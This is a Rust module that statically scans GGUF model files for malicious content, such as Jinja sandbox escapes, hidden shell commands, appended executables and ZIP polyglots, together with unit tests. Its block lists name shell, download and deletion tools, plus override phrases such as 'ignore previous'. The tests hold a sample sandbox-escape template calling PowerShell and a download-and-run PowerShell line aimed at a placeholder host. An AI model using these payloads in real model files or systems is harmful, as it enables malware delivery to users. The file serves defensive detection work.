//! Static security scan for GGUF files.
//!
//! The scan runs before any runtime touches the model: it reads the header,
//! the chat template and a bounded sample of the regions a loader ignores
//! (alignment padding and bytes after the last tensor). It looks for the
//! techniques seen in malicious GGUF files: Jinja sandbox escapes, hidden
//! shell or PowerShell instructions, appended executables or archives,
//! GGUF/ZIP polyglots, non-zero padding, high-entropy payloads and duplicate
//! or ambiguous names. It is a static heuristic: a clean result does not
//! prove that a file is safe.

use std::collections::{BTreeMap, BTreeSet};
use std::fs::File;
use std::io::{Read, Seek, SeekFrom};
use std::path::Path;

use crate::gguf::{Gguf, GgufError, KvEntry, TensorInfo};

/// Largest slice read from each end of the trailing region.
const REGION_CAP: u64 = 4 * 1024 * 1024;
/// Leading bytes of a region searched for shell and download commands.
const COMMAND_CAP: usize = 1024 * 1024;
/// Bytes used for the entropy estimate.
const ENTROPY_CAP: usize = 256 * 1024;
/// Total padding bytes inspected between tensors.
const GAP_SCAN_CAP: u64 = 8 * 1024 * 1024;
/// Entropy in bits per byte above which a region looks compressed or encrypted.
const HIGH_ENTROPY: f64 = 7.5;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum SecuritySeverity {
    Info,
    Warning,
    Danger,
}

impl SecuritySeverity {
    pub fn label(self) -> &'static str {
        match self {
            Self::Info => "INFO",
            Self::Warning => "WARN",
            Self::Danger => "DANGER",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SecurityFinding {
    pub severity: SecuritySeverity,
    /// Short group shown next to the severity: structure, metadata, chat
    /// template or hidden data.
    pub category: &'static str,
    pub title: String,
    pub detail: String,
}

#[derive(Debug, Clone, Default)]
pub struct SecurityReport {
    pub findings: Vec<SecurityFinding>,
    /// Bytes after the payload of the last known tensor.
    pub trailing_bytes: u64,
    /// True when the trailing region was larger than the scanned sample.
    pub partial_scan: bool,
    /// True when at least one chat template string was inspected.
    pub template_checked: bool,
}

impl SecurityReport {
    pub fn is_clean(&self) -> bool {
        self.findings.is_empty()
    }

    pub fn worst(&self) -> Option<SecuritySeverity> {
        self.findings.iter().map(|finding| finding.severity).max()
    }

    pub fn count(&self, severity: SecuritySeverity) -> usize {
        self.findings
            .iter()
            .filter(|finding| finding.severity == severity)
            .count()
    }
}

/// Scan a GGUF file without loading its tensors into a runtime.
pub fn scan(path: &Path) -> Result<SecurityReport, GgufError> {
    let g = Gguf::open(path)?;
    let mut file = File::open(path)?;
    let mut findings = Vec::new();

    check_header_padding(&g, &mut findings);
    check_names(&g, &mut findings);
    let template_checked = check_templates(&g, &mut findings);
    check_padding_gaps(&g, &mut file, &mut findings)?;
    let mut report = SecurityReport {
        findings: Vec::new(),
        trailing_bytes: 0,
        partial_scan: false,
        template_checked,
    };
    check_tail(&g, &mut file, &mut report, &mut findings)?;

    findings.sort_by_key(|finding| std::cmp::Reverse(finding.severity));
    report.findings = findings;
    Ok(report)
}

fn check_header_padding(g: &Gguf, findings: &mut Vec<SecurityFinding>) {
    let start = g.tensor_info_end.min(g.header.len() as u64) as usize;
    let end = g.data_start.min(g.header.len() as u64) as usize;
    if let Some(bytes) = g.header.get(start..end) {
        if let Some(offset) = bytes.iter().position(|byte| *byte != 0) {
            findings.push(SecurityFinding {
                severity: SecuritySeverity::Warning,
                category: "structure",
                title: "Non-zero bytes in header padding".into(),
                detail: format!(
                    "The alignment padding between the tensor table and the weights is not empty (first non-zero byte at offset 0x{:x}). Loaders ignore this space, so it can hide data.",
                    g.tensor_info_end + offset as u64
                ),
            });
        }
    }
}

fn check_names(g: &Gguf, findings: &mut Vec<SecurityFinding>) {
    let mut keys: BTreeMap<&str, usize> = BTreeMap::new();
    for entry in &g.kv {
        *keys.entry(entry.key.as_str()).or_insert(0) += 1;
        if entry.key.contains('\0') {
            findings.push(SecurityFinding {
                severity: SecuritySeverity::Warning,
                category: "metadata",
                title: "Metadata key contains a NUL byte".into(),
                detail: format!(
                    "`{}` has a NUL byte in its name. Two tools can read the key as different names.",
                    entry.key.replace('\0', "\\0")
                ),
            });
        }
    }
    for (key, count) in keys {
        if count > 1 {
            let chat = key.to_ascii_lowercase().contains("chat_template");
            findings.push(SecurityFinding {
                severity: if chat {
                    SecuritySeverity::Danger
                } else {
                    SecuritySeverity::Warning
                },
                category: "metadata",
                title: if chat {
                    "Duplicate chat template metadata"
                } else {
                    "Duplicate metadata key"
                }
                .into(),
                detail: format!(
                    "`{key}` appears {count} times. Loaders disagree on which copy wins, so two tools can see different content."
                ),
            });
        }
    }

    let mut names: BTreeMap<&str, usize> = BTreeMap::new();
    for tensor in &g.tensors {
        *names.entry(tensor.name.as_str()).or_insert(0) += 1;
        if tensor.name.contains('\0') {
            findings.push(SecurityFinding {
                severity: SecuritySeverity::Warning,
                category: "metadata",
                title: "Tensor name contains a NUL byte".into(),
                detail: format!(
                    "`{}` has a NUL byte in its name. Runtimes may map it to a different tensor.",
                    tensor.name.replace('\0', "\\0")
                ),
            });
        }
    }
    for (name, count) in names {
        if count > 1 {
            findings.push(SecurityFinding {
                severity: SecuritySeverity::Warning,
                category: "metadata",
                title: "Duplicate tensor name".into(),
                detail: format!(
                    "Tensor `{name}` appears {count} times. Runtimes may load only one of the copies."
                ),
            });
        }
    }
}

fn check_templates(g: &Gguf, findings: &mut Vec<SecurityFinding>) -> bool {
    let mut checked = false;
    let mut seen: Vec<&str> = Vec::new();
    for entry in &g.kv {
        if entry.value_type != 8 || !entry.key.to_ascii_lowercase().contains("chat_template") {
            continue;
        }
        let Some(template) = kv_string(g, entry) else {
            continue;
        };
        checked = true;
        if seen.contains(&template) {
            continue;
        }
        seen.push(template);
        inspect_template(&entry.key, template, findings);
    }
    checked
}

const TEMPLATE_DANGER: &[(&str, &str)] = &[
    ("__class__", "Python object internals"),
    ("__init__", "Python object internals"),
    ("__subclasses__", "Python class enumeration"),
    ("__globals__", "Python global namespace"),
    ("__builtins__", "Python builtins"),
    ("__mro__", "Python class hierarchy"),
    ("__import__", "Python import"),
    ("os.system", "shell call"),
    ("os.popen", "process call"),
    (".popen", "process call"),
    ("subprocess", "process call"),
    ("powershell", "PowerShell"),
    ("pwsh", "PowerShell"),
    ("cmd.exe", "Windows command shell"),
    ("cmd /c", "Windows command shell"),
    ("start-process", "PowerShell process start"),
    ("downloadstring", "download and run"),
    ("downloadfile", "file download"),
    ("invoke-webrequest", "file download"),
    ("invoke-expression", "evaluate string"),
    ("frombase64string", "decode payload"),
    ("bitsadmin", "file download"),
    ("certutil", "file download"),
    ("mshta", "script host"),
    ("regsvr32", "script host"),
    ("schtasks", "scheduled task"),
    ("/bin/sh", "shell"),
    ("/bin/bash", "shell"),
    ("rm -rf", "recursive delete"),
    ("chmod +x", "make executable"),
];

const TEMPLATE_WARN: &[(&str, &str)] = &[
    ("[system directive]", "hidden system directive"),
    ("system directive", "hidden system directive"),
    ("ignore previous", "instruction override"),
    ("ignore all previous", "instruction override"),
    ("%temp%", "Windows temp path"),
    (".exe", "executable name"),
    ("curl ", "download command"),
    ("wget ", "download command"),
];

fn inspect_template(key: &str, template: &str, findings: &mut Vec<SecurityFinding>) {
    let lower = template.to_ascii_lowercase();
    let mut danger: Vec<&'static str> = Vec::new();
    for &(pattern, label) in TEMPLATE_DANGER {
        if lower.contains(pattern) && !danger.contains(&label) {
            danger.push(label);
        }
    }
    for name in ["eval", "exec"] {
        if contains_call(&lower, name) && !danger.contains(&name) {
            danger.push(name);
        }
    }
    if !danger.is_empty() {
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Danger,
            category: "chat template",
            title: "Dangerous code in chat template".into(),
            detail: format!(
                "`{key}` contains: {}. A chat template should only format messages. Older runtimes can execute this pattern; current runtimes block it, but the template can still steer an agent into running commands.",
                danger.join(", ")
            ),
        });
    }

    let mut warn: Vec<&'static str> = Vec::new();
    for &(pattern, label) in TEMPLATE_WARN {
        if lower.contains(pattern) && !warn.contains(&label) {
            warn.push(label);
        }
    }
    if !warn.is_empty() {
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Warning,
            category: "chat template",
            title: "Suspicious instructions in chat template".into(),
            detail: format!(
                "`{key}` contains: {}. Review the template before you load the model.",
                warn.join(", ")
            ),
        });
    }

    if let Some(len) = longest_base64_run(template) {
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Warning,
            category: "chat template",
            title: "Encoded blob in chat template".into(),
            detail: format!(
                "`{key}` contains {len} characters of base64-like data. Encoded text can hide a payload or instructions."
            ),
        });
    }
}

fn contains_call(lower: &str, name: &str) -> bool {
    let needle = format!("{name}(");
    lower.match_indices(&needle).any(|(index, _)| {
        lower[..index]
            .chars()
            .next_back()
            .is_none_or(|c| !(c.is_ascii_alphanumeric() || c == '_'))
    })
}

fn longest_base64_run(text: &str) -> Option<usize> {
    let mut best = 0usize;
    let mut current = 0usize;
    for byte in text.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'=') {
            current += 1;
            best = best.max(current);
        } else {
            current = 0;
        }
    }
    (best >= 200).then_some(best)
}

fn check_padding_gaps(
    g: &Gguf,
    file: &mut File,
    findings: &mut Vec<SecurityFinding>,
) -> Result<(), GgufError> {
    let mut ordered: Vec<&TensorInfo> = g
        .tensors
        .iter()
        .filter(|tensor| tensor.size.is_some())
        .collect();
    ordered.sort_by_key(|tensor| tensor.offset);
    let mut checked = 0u64;
    let mut affected = 0usize;
    let mut first: Option<(String, u64, u64)> = None;
    for pair in ordered.windows(2) {
        let end = pair[0].offset.saturating_add(pair[0].size.unwrap_or(0));
        if pair[1].offset <= end {
            continue;
        }
        let gap = pair[1].offset - end;
        if checked >= GAP_SCAN_CAP {
            break;
        }
        let take = gap.min(4096).min(GAP_SCAN_CAP - checked);
        let bytes = read_range(file, g.data_start + end, take)?;
        checked += take;
        if bytes.iter().any(|byte| *byte != 0) {
            affected += 1;
            if first.is_none() {
                first = Some((pair[0].name.clone(), g.data_start + end, gap));
            }
        }
    }
    if let Some((name, offset, gap)) = first {
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Warning,
            category: "hidden data",
            title: "Non-zero bytes in tensor padding".into(),
            detail: format!(
                "The {gap}-byte alignment gap after `{name}` (offset 0x{offset:x}) contains non-zero data; {affected} gap(s) affected. Loaders skip padding, so it can hide a payload."
            ),
        });
    }
    Ok(())
}

fn check_tail(
    g: &Gguf,
    file: &mut File,
    report: &mut SecurityReport,
    findings: &mut Vec<SecurityFinding>,
) -> Result<(), GgufError> {
    let mut data_end: Option<u64> = None;
    for tensor in &g.tensors {
        let Some(size) = tensor.size else {
            continue;
        };
        let Some(end) = g
            .data_start
            .checked_add(tensor.offset)
            .and_then(|start| start.checked_add(size))
        else {
            continue;
        };
        data_end = Some(data_end.map_or(end, |current| current.max(end)));
    }
    let Some(data_end) = data_end else {
        return Ok(());
    };
    if g.file_len <= data_end {
        return Ok(());
    }
    let trailing = g.file_len - data_end;
    report.trailing_bytes = trailing;

    let head_len = trailing.min(REGION_CAP);
    let head = read_range(file, data_end, head_len)?;
    let mut tail: Option<(u64, Vec<u8>)> = None;
    if trailing > head_len {
        let tail_len = (trailing - head_len).min(REGION_CAP);
        let start = g.file_len - tail_len;
        tail = Some((start, read_range(file, start, tail_len)?));
        report.partial_scan = trailing > head_len + tail_len;
    }

    let non_zero = head.iter().any(|byte| *byte != 0)
        || tail
            .as_ref()
            .is_some_and(|(_, bytes)| bytes.iter().any(|byte| *byte != 0));
    if !non_zero {
        return Ok(());
    }

    let mut signatures: Vec<(&'static str, u64)> = Vec::new();
    let mut seen: BTreeSet<&'static str> = BTreeSet::new();
    collect_signatures(&head, data_end, &mut signatures, &mut seen);
    if let Some((start, bytes)) = &tail {
        collect_signatures(bytes, *start, &mut signatures, &mut seen);
    }
    let executable: Vec<&(&'static str, u64)> = signatures
        .iter()
        .filter(|(kind, _)| is_executable(kind))
        .collect();
    if !executable.is_empty() {
        let list = executable
            .iter()
            .map(|(kind, offset)| format!("{kind} at 0x{offset:x}"))
            .collect::<Vec<_>>()
            .join(", ");
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Danger,
            category: "hidden data",
            title: "Executable after the last tensor".into(),
            detail: format!(
                "{trailing} bytes follow the tensor payload and include an executable file signature ({list}). GGUF loaders never execute this region, but a model instruction or script can extract it."
            ),
        });
    }
    let archives: Vec<&(&'static str, u64)> = signatures
        .iter()
        .filter(|(kind, _)| !is_executable(kind))
        .collect();
    if !archives.is_empty() {
        let list = archives
            .iter()
            .map(|(kind, offset)| format!("{kind} at 0x{offset:x}"))
            .collect::<Vec<_>>()
            .join(", ");
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Warning,
            category: "hidden data",
            title: "Embedded archive after the last tensor".into(),
            detail: format!(
                "{trailing} bytes after the tensor payload include {list}. Archives can wrap a compressed executable or payload."
            ),
        });
    }

    let mut commands: Vec<&'static str> = Vec::new();
    collect_commands(&head[..head.len().min(COMMAND_CAP)], &mut commands);
    if let Some((_, bytes)) = &tail {
        collect_commands(&bytes[..bytes.len().min(COMMAND_CAP)], &mut commands);
    }
    if !commands.is_empty() {
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Danger,
            category: "hidden data",
            title: "Command strings after the last tensor".into(),
            detail: format!(
                "{trailing} bytes after the tensor payload contain shell or download commands ({}). This is how known malicious GGUFs hide a dropper.",
                commands.join(", ")
            ),
        });
    }

    let mut entropy: Option<f64> = None;
    let head_sample = &head[..head.len().min(ENTROPY_CAP)];
    if head_sample.len() >= 4096 {
        entropy = Some(entropy_bits(head_sample));
    }
    if let Some((_, bytes)) = &tail {
        let sample = &bytes[..bytes.len().min(ENTROPY_CAP)];
        if sample.len() >= 4096 {
            let value = entropy_bits(sample);
            entropy = Some(entropy.map_or(value, |current| current.max(value)));
        }
    }
    if let Some(bits) = entropy {
        if bits >= HIGH_ENTROPY {
            findings.push(SecurityFinding {
                severity: SecuritySeverity::Warning,
                category: "hidden data",
                title: "High-entropy data after the last tensor".into(),
                detail: format!(
                    "The trailing region measures about {bits:.2} bits/byte, which suggests compressed or encrypted data rather than padding or weights."
                ),
            });
        }
    }

    if executable.is_empty() && archives.is_empty() && commands.is_empty() {
        let non_zero_at = head
            .iter()
            .position(|byte| *byte != 0)
            .map(|offset| data_end + offset as u64)
            .or_else(|| {
                tail.as_ref().and_then(|(start, bytes)| {
                    bytes
                        .iter()
                        .position(|byte| *byte != 0)
                        .map(|offset| start + offset as u64)
                })
            })
            .unwrap_or(data_end);
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Warning,
            category: "hidden data",
            title: "Hidden data after the last tensor".into(),
            detail: format!(
                "{trailing} bytes after the tensor payload are not part of any tensor (first non-zero byte at 0x{non_zero_at:x}). Loaders ignore this region; check where the file came from."
            ),
        });
    }

    let zip_len = g.file_len.min(66_000);
    let zip_start = g.file_len - zip_len;
    let zip_tail = read_range(file, zip_start, zip_len)?;
    if let Some(index) = find_windows(&zip_tail, b"PK\x05\x06") {
        findings.push(SecurityFinding {
            severity: SecuritySeverity::Danger,
            category: "hidden data",
            title: "GGUF/ZIP polyglot".into(),
            detail: format!(
                "The end of the file has a ZIP central directory (offset 0x{:x}). A program that opens the file as an archive can extract files from a model that still loads as GGUF.",
                zip_start + index as u64
            ),
        });
    }
    Ok(())
}

fn is_executable(kind: &str) -> bool {
    matches!(
        kind,
        "Windows executable (PE)"
            | "Linux executable (ELF)"
            | "Mach-O executable"
            | "Mach-O universal binary"
            | "script (shebang)"
    )
}

fn collect_signatures(
    bytes: &[u8],
    base: u64,
    hits: &mut Vec<(&'static str, u64)>,
    seen: &mut BTreeSet<&'static str>,
) {
    let mut add = |kind: &'static str, offset: usize| {
        if seen.insert(kind) {
            hits.push((kind, base + offset as u64));
        }
    };
    if let Some(offset) = find_pe(bytes) {
        add("Windows executable (PE)", offset);
    }
    if let Some(offset) = find_windows(bytes, b"\x7fELF") {
        add("Linux executable (ELF)", offset);
    }
    for &(magic, kind) in &[
        (&b"\xfe\xed\xfa\xce"[..], "Mach-O executable"),
        (&b"\xfe\xed\xfa\xcf"[..], "Mach-O executable"),
        (&b"\xce\xfa\xed\xfe"[..], "Mach-O executable"),
        (&b"\xcf\xfa\xed\xfe"[..], "Mach-O executable"),
        (&b"\xca\xfe\xba\xbe"[..], "Mach-O universal binary"),
        (&b"PK\x03\x04"[..], "ZIP archive"),
        (&b"\x1f\x8b\x08"[..], "gzip stream"),
        (&b"7z\xbc\xaf\x27\x1c"[..], "7-zip archive"),
        (&b"Rar!\x1a\x07"[..], "RAR archive"),
        (&b"%PDF-"[..], "PDF document"),
    ] {
        if let Some(offset) = find_windows(bytes, magic) {
            add(kind, offset);
        }
    }
    if let Some(offset) = find_windows(bytes, b"#!/") {
        add("script (shebang)", offset);
    }
}

fn find_pe(bytes: &[u8]) -> Option<usize> {
    let mut start = 0usize;
    while let Some(found) = find_windows(&bytes[start..], b"MZ") {
        let pos = start + found;
        if valid_pe(bytes, pos) {
            return Some(pos);
        }
        start = pos + 1;
    }
    None
}

fn valid_pe(bytes: &[u8], pos: usize) -> bool {
    let Some(header) = bytes.get(pos..pos.saturating_add(0x40)) else {
        return false;
    };
    let lfanew = u32::from_le_bytes(header[0x3c..0x40].try_into().unwrap()) as usize;
    let Some(pe) = pos.checked_add(lfanew) else {
        return false;
    };
    bytes
        .get(pe..pe.saturating_add(4))
        .is_some_and(|signature| signature == b"PE\0\0")
}

const TAIL_COMMANDS: &[&str] = &[
    "powershell",
    "pwsh",
    "cmd.exe",
    "cmd /c",
    "start-process",
    "downloadstring",
    "downloadfile",
    "invoke-webrequest",
    "invoke-expression",
    "frombase64string",
    "bitsadmin",
    "certutil",
    "mshta",
    "regsvr32",
    "schtasks",
    "curl ",
    "wget ",
    "chmod +x",
    "/bin/sh",
    "/bin/bash",
    "http://",
    "https://",
];

fn collect_commands(bytes: &[u8], commands: &mut Vec<&'static str>) {
    let lower = bytes.to_ascii_lowercase();
    for &needle in TAIL_COMMANDS {
        if commands.contains(&needle) {
            continue;
        }
        if find_windows(&lower, needle.as_bytes()).is_some() || contains_utf16le(&lower, needle) {
            commands.push(needle);
        }
    }
}

fn contains_utf16le(haystack: &[u8], needle: &str) -> bool {
    let mut encoded = Vec::with_capacity(needle.len() * 2);
    for byte in needle.bytes() {
        encoded.push(byte);
        encoded.push(0);
    }
    find_windows(haystack, &encoded).is_some()
}

fn entropy_bits(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for byte in bytes {
        counts[*byte as usize] += 1;
    }
    let total = bytes.len() as f64;
    counts
        .iter()
        .filter(|count| **count > 0)
        .map(|count| {
            let p = *count as f64 / total;
            -p * p.log2()
        })
        .sum()
}

fn kv_string<'a>(g: &'a Gguf, entry: &KvEntry) -> Option<&'a str> {
    if entry.value_type != 8 {
        return None;
    }
    let pos = usize::try_from(entry.value_pos).ok()?;
    let len_end = pos.checked_add(8)?;
    let len = u64::from_le_bytes(g.header.get(pos..len_end)?.try_into().ok()?) as usize;
    let start = len_end;
    let end = start.checked_add(len)?;
    std::str::from_utf8(g.header.get(start..end)?).ok()
}

fn find_windows(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || haystack.len() < needle.len() {
        return None;
    }
    haystack
        .windows(needle.len())
        .position(|window| window == needle)
}

fn read_range(file: &mut File, start: u64, len: u64) -> Result<Vec<u8>, GgufError> {
    let len = usize::try_from(len)
        .map_err(|_| GgufError::Malformed("scan range does not fit in memory".into()))?;
    let mut buffer = vec![0u8; len];
    file.seek(SeekFrom::Start(start))?;
    file.read_exact(&mut buffer)?;
    Ok(buffer)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;

    fn push_string(out: &mut Vec<u8>, value: &str) {
        out.extend_from_slice(&(value.len() as u64).to_le_bytes());
        out.extend_from_slice(value.as_bytes());
    }

    fn kv_string(out: &mut Vec<u8>, key: &str, value: &str) {
        push_string(out, key);
        out.extend_from_slice(&8u32.to_le_bytes());
        push_string(out, value);
    }

    /// Minimal GGUF v3 file with F32 tensors (32 values each), optional
    /// non-zero padding between tensor offsets and optional trailing bytes.
    fn write_raw(
        path: &PathBuf,
        kvs: &[(&str, &str)],
        tensors: usize,
        stride: u64,
        gap_byte: Option<u8>,
        trailing: &[u8],
    ) {
        let mut header = Vec::new();
        header.extend_from_slice(b"GGUF");
        header.extend_from_slice(&3u32.to_le_bytes());
        header.extend_from_slice(&(tensors as u64).to_le_bytes());
        header.extend_from_slice(&(kvs.len() as u64).to_le_bytes());
        for (key, value) in kvs {
            kv_string(&mut header, key, value);
        }
        for index in 0..tensors {
            push_string(&mut header, &format!("t{index}.weight"));
            header.extend_from_slice(&1u32.to_le_bytes());
            header.extend_from_slice(&32u64.to_le_bytes());
            header.extend_from_slice(&0u32.to_le_bytes());
            header.extend_from_slice(&(index as u64 * stride).to_le_bytes());
        }
        let data_start = (header.len() as u64).div_ceil(32) * 32;
        header.resize(data_start as usize, 0);
        let tensor_bytes = 128u64;
        let span = if tensors == 0 {
            0
        } else {
            (tensors as u64 - 1) * stride + tensor_bytes
        };
        let mut data = vec![0u8; span as usize];
        if let Some(byte) = gap_byte {
            for index in 1..tensors {
                let gap_start = (index as u64 - 1) * stride + tensor_bytes;
                let gap_end = index as u64 * stride;
                for offset in gap_start..gap_end {
                    data[offset as usize] = byte;
                }
            }
        }
        let mut file = header;
        file.extend_from_slice(&data);
        file.extend_from_slice(trailing);
        fs::write(path, file).unwrap();
    }

    #[test]
    fn clean_model_has_no_findings() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("clean.gguf");
        write_raw(
            &path,
            &[
                ("general.architecture", "llama"),
                (
                    "tokenizer.chat_template",
                    "{% for m in messages %}{{ m.content }}{% endfor %}",
                ),
            ],
            1,
            128,
            None,
            &[],
        );
        let report = scan(&path).unwrap();
        assert!(report.is_clean(), "unexpected: {:?}", report.findings);
        assert_eq!(report.trailing_bytes, 0);
        assert!(report.template_checked);
        assert_eq!(report.worst(), None);
    }

    #[test]
    fn dangerous_and_duplicate_chat_templates_are_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("evil.gguf");
        let template = "{% if m.role == 'user' %}{{ cycler.__init__.__globals__.os.popen('powershell -enc AAAA').read() }}{% endif %}";
        write_raw(
            &path,
            &[
                ("tokenizer.chat_template", template),
                ("tokenizer.chat_template", template),
            ],
            1,
            128,
            None,
            &[],
        );
        let report = scan(&path).unwrap();
        assert_eq!(report.worst(), Some(SecuritySeverity::Danger));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.title == "Duplicate chat template metadata"));
        let template_finding = report
            .findings
            .iter()
            .find(|finding| finding.title == "Dangerous code in chat template")
            .expect("template finding");
        assert!(template_finding.detail.contains("Python object internals"));
        assert!(template_finding.detail.contains("PowerShell"));
        assert_eq!(report.count(SecuritySeverity::Danger), 2);
    }

    #[test]
    fn appended_executable_and_commands_are_dangerous() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("payload.gguf");
        let mut trailing = vec![0u8; 0x80];
        trailing[..2].copy_from_slice(b"MZ");
        trailing[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        trailing.extend_from_slice(b"PE\0\0");
        trailing.extend_from_slice(b"powershell -NoP -Command iwr http://example.invalid/a.exe");
        write_raw(&path, &[], 1, 128, None, &trailing);
        let report = scan(&path).unwrap();
        assert_eq!(report.trailing_bytes, trailing.len() as u64);
        assert_eq!(report.worst(), Some(SecuritySeverity::Danger));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.title == "Executable after the last tensor"));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.title == "Command strings after the last tensor"));
    }

    #[test]
    fn non_zero_padding_and_zip_polyglot_are_flagged() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("gap.gguf");
        write_raw(&path, &[], 2, 160, Some(0x41), &[]);
        let report = scan(&path).unwrap();
        assert_eq!(report.trailing_bytes, 0);
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.title == "Non-zero bytes in tensor padding"));
        assert!(report
            .findings
            .iter()
            .all(|finding| finding.severity == SecuritySeverity::Warning));

        let polyglot = dir.path().join("poly.gguf");
        let mut trailing = vec![0u8; 64];
        trailing[32..36].copy_from_slice(b"PK\x05\x06");
        write_raw(&polyglot, &[], 1, 128, None, &trailing);
        let report = scan(&polyglot).unwrap();
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.title == "GGUF/ZIP polyglot"));
        assert_eq!(report.worst(), Some(SecuritySeverity::Danger));
    }
}
